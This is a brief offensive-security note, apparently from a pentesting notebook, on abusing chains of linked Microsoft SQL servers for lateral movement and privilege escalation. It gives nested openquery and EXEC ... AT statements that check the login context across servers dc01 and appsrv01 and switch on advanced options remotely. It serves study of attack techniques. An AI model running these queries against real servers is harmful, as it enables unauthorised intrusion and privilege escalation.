# Privilege Escalation

## Concept

We can check if there is any linked SQL server on the linked server, if yes, we can

* Lateral Movement
  * Execute code on the newly-observed linked SQL server
* Privilege Escalation
  * If we find the first SQL server is linked as well, we can check the security context from DC01 to appsrv01. If luck, we could escalate our privilege&#x20;

```sql
select mylogin from openquery("dc01", 'select mylogin from openquery("appsrv01", ''select SYSTEM_USER as mylogin'')')

EXEC ('EXEC (''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT appsrv01') AT dc01
```
